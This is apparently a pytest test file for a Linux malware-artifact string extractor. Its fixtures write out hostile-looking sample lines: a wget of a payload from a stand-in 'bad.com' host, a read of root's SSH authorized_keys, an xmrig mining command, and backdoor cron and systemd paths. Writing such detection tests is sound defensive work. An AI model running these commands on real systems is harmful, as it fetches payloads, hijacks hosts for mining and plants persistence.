"""Tests for kursak.core.strings — string extraction and Linux artifact detection."""

from pathlib import Path

import pytest

from kursak.core.strings import extract_strings, is_valid_linux_path
from kursak.core.exceptions import FileAccessError


class TestIsValidLinuxPath:
    """Path validation and false-positive filtering."""

    @pytest.mark.parametrize("path", ["/usr/bin/ls", "/etc/passwd", "/tmp/evil", "/var/log/syslog"])
    def test_valid_paths(self, path: str):
        assert is_valid_linux_path(path) is True

    @pytest.mark.parametrize("path", ["/t", "/u", "/H", "/L", "/w", "/=", "/%s%s%s", "/%d/%y"])
    def test_short_or_format_paths_filtered(self, path: str):
        assert is_valid_linux_path(path) is False

    @pytest.mark.parametrize("path", ["http://evil.com", "https://x.org", "hxxp://foo.bar"])
    def test_urls_rejected(self, path: str):
        assert is_valid_linux_path(path) is False

    def test_paths_with_special_chars_filtered(self):
        assert is_valid_linux_path("/usr/lib/%s") is False
        assert is_valid_linux_path("/etc/foo=bar") is False

    def test_single_component_filtered(self):
        # Single slash paths like "/foo" need at least 2 slashes
        assert is_valid_linux_path("/foo") is False

    def test_domain_suffix_rejected(self):
        assert is_valid_linux_path("/path/to/gnu.org") is False
        assert is_valid_linux_path("/some/file.com") is False

    def test_tmp_single_component_allowed(self):
        assert is_valid_linux_path("/tmp/x") is True

    def test_proc_single_component_allowed(self):
        assert is_valid_linux_path("/proc/self") is True

    def test_empty_string(self):
        assert is_valid_linux_path("") is False

    def test_invalid_prefix(self):
        assert is_valid_linux_path("/opt/something/here") is False


class TestExtractStrings:
    """String extraction from files."""

    def test_urls_extracted(self, sample_text: Path):
        res = extract_strings(sample_text)
        assert res.urls
        assert any("evil.example.com" in u for u in res.urls)

    def test_systemd_artifacts(self, sample_text: Path):
        res = extract_strings(sample_text)
        assert res.systemd_artifacts

    def test_preload_artifacts(self, sample_text: Path):
        res = extract_strings(sample_text)
        assert res.preload_artifacts
        assert any("LD_PRELOAD" in p for p in res.preload_artifacts)

    def test_total_strings_count(self, sample_text: Path):
        res = extract_strings(sample_text)
        assert res.total_strings > 0

    def test_benign_file_minimal_artifacts(self, benign_text: Path):
        res = extract_strings(benign_text)
        assert not res.preload_artifacts
        assert not res.ssh_artifacts
        assert not res.shell_commands

    def test_shell_commands_detected(self, tmp_path: Path):
        p = tmp_path / "shell.txt"
        p.write_text("wget http://bad.com/payload\nbash -c 'id'\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.shell_commands

    def test_persistence_paths_detected(self, tmp_path: Path):
        p = tmp_path / "persist.txt"
        p.write_text("/etc/cron.d/backdoor\n/etc/systemd/system/evil.service\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.persistence_paths
        assert res.cron_artifacts
        assert res.systemd_artifacts

    def test_ssh_artifacts_detected(self, tmp_path: Path):
        p = tmp_path / "ssh.txt"
        p.write_text("cat /root/.ssh/authorized_keys\nid_rsa private key\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.ssh_artifacts

    def test_nonexistent_raises(self, tmp_path: Path):
        with pytest.raises(FileAccessError):
            extract_strings(tmp_path / "nope")

    def test_crypto_keywords(self, tmp_path: Path):
        p = tmp_path / "miner.txt"
        p.write_text("xmrig --pool stratum+tcp://pool.example.com:3333\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.crypto_keywords

    def test_temp_paths(self, tmp_path: Path):
        p = tmp_path / "tmp.txt"
        p.write_text("/tmp/backdoor\n/dev/shm/.hidden\n/var/tmp/payload\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.temp_paths
        assert res.dev_shm_paths

    def test_ip_extraction(self, tmp_path: Path):
        p = tmp_path / "ips.txt"
        p.write_text("connect to 192.168.1.100 and 8.8.8.8\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.ip_addresses

    def test_domain_extraction(self, tmp_path: Path):
        p = tmp_path / "domains.txt"
        p.write_text("resolve evil.example.com and c2.malware.xyz\n", encoding="utf-8")
        res = extract_strings(p)
        assert res.domains

    def test_max_strings_limit(self, tmp_path: Path):
        p = tmp_path / "big.txt"
        p.write_text("\n".join(f"string_{i}" for i in range(60000)), encoding="utf-8")
        res = extract_strings(p, max_strings=100)
        assert res.total_strings <= 100
